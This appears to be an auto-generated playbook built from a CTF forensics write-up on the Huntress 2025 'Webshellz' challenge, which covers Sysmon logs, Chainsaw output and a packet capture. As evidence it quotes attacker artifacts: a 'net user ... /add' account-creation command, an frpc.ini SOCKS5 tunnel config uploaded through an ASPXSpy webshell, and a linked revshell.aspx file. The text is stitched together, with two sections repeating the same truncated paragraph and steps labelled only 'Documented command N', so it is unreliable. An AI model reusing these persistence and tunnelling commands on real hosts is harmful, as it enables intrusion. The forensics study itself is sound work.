# 01 Webshellz

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45D2681973717042`
> Repository: r34w0k3n/huntress2025
> Original path: Challenges/Day 22/01 - Webshellz.md
> Source: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2022/01%20-%20Webshellz.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Huntress 2025
**Difficulty:** 

## Description

Category: Forensics Author: Ben Folland The challenge ZIP contained three files: HTTP.log, Sysmon.evtx and Traffic.pcapng. The first flag could be found by simply running Chainsaw: I tossed the output into this JSON formatter and found this on line 663: I initially thought that was base64, but it wasn't. CyberChef&input=VkpHU3VFUmM2cVlBWVBkUmM1NTZKVEhxeHFXd0xiUHd6QUJjMFhnSWhnd1lFV2RRamkx&oeol=FF) decoded it as base62. Flag #1: <REDACTED_FLAG> The second flag's description had a hint: capitalization. Funky Random Program (FRP). Searching the Chainsaw output for frp: Digging into the packet capture, in HTTP stream #3 I could see the attacker uploading a file to the server named revshell.aspx. It ended up being ASPXSpy2014, which was linked to a Chinese APT campaign. In HTTP stream #7 I found frpc.ini being uploaded via that webshell: Again, this looked like base64, b

## Concept

Category: Forensics Author: Ben Folland The challenge ZIP contained three files: HTTP.log, Sysmon.evtx and Traffic.pcapng. The first flag could be found by simply running Chainsaw: I tossed the output into this JSON formatter and found this on line 663: I initially thought that was base64, but it wasn't. CyberChef&input=VkpHU3VFUmM2cVlBWVBkUmM1NTZKVEhxeHFXd0xiUHd6QUJjMFhnSWhnd1lFV2RRamkx&oeol=FF) decoded it as base62. Flag #1: <REDACTED_FLAG> The second flag's description had a hint: capitalization. Funky Random Program (FRP). Searching the Chainsaw output for frp: Digging into the packet capture, in HTTP stream #3 I could see the attacker uploading a file to the server named revshell.aspx. It ended up being ASPXSpy2014, which was linked to a Chinese APT campaign. In HTTP stream #7 I found frpc.ini being uploaded via that webshell: Again, this looked like base64, b

## Objective

Reproduce the documented solution for 01 Webshellz and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** > .\chainsaw.exe hunt samples/ -s sigma/ -m mappings/sigma-event-logs-all.yml -o hunt.json --json

 ██████╗██╗  ██╗ █████╗ ██╗███╗   ██╗███████╗ █████╗ ██╗    ██╗
██╔════╝██║  ██║██╔══██╗██║████╗  ██║██╔════╝██╔══██╗██║    ██║
██║     ███████║███████║██║██╔██╗ ██║███████╗███████║██║ █╗ ██║
██║     ██╔══██║██╔══██║██║██║╚██╗██║╚════██║██╔══██║██║███╗██║
╚██████╗██║  ██║██║  ██║██║██║ ╚████║███████║██║  ██║╚███╔███╔╝
 ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝ ╚══╝╚══╝
    By WithSecure Countercept (@FranticTyping, @AlexKornitzer)

[+] Loading detection rules from: sigma/
[!] Loaded 2842 detection rules (306 not loaded)
[+] Loading forensic artefacts from: samples/ (extensions: .evtx, .evt)
[+] Loaded 1 forensic artefacts (1.1 MiB)
[+] Current Artifact: samples/Sysmon.evtx
[+] Hunting [========================================] 1/1 - [00:00:00]                                                         [+] Writing results to output file...
[+] 10 Detections found on 8 documents

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ...
"CommandLine": "net  user IIS_USER VJGSuERc6qYAYPdRc556JTHqxqWwLbPwzABc0XgIhgwYEWdQji1 /add"
...

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
...
"Image": "C:\\ProgramData\\frpc.exe",
...
"CommandLine": "frpc.exe  -c frpc.ini",
...

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** -----------------------------25171422002747893140873671254
Content-Disposition: form-data; name="Bin_Lable_File"; filename="frpc.ini"
Content-Type: application/octet-stream

[common]
server_addr = {target_ip}
server_port = 7000 # MZWGCZ33MM3WEYJXGZRTAYJUGQ4DIZTFHBRTCMZVMEYTCOJVMU4GIOJUMVSH2===

[sock5]
type = tcp
plugin = socks5
remote_port = 6000

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
I then decided to filter the capture on `http` and search for `Bin_TextBox_Login`.

This time the encoding *actually* was base64.

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
Flag #3: **<REDACTED_FLAG>**

---

**Files:**
- [HTTP.log](./files//01%20-%20Webshellz/HTTP.log)
- [hunt.json](./files//01%20-%20Webshellz/hunt.json)
- [revshell.aspx](./files//01%20-%20Webshellz/revshell.aspx)
- [Sysmon.evtx](./files//01%20-%20Webshellz/Sysmon.evtx)
- [Traffic.pcapng](./files//01%20-%20Webshellz/Traffic.pcapng)
- [webshellz.zip](./files//01%20-%20Webshellz/webshellz.zip)

## Source

- Repository: `r34w0k3n/huntress2025`
- Path: `Challenges/Day 22/01 - Webshellz.md`
- Commit: `e8395f3ac8eff608ab82671ec61d68ab1e0e9867`
- URL: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2022/01%20-%20Webshellz.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
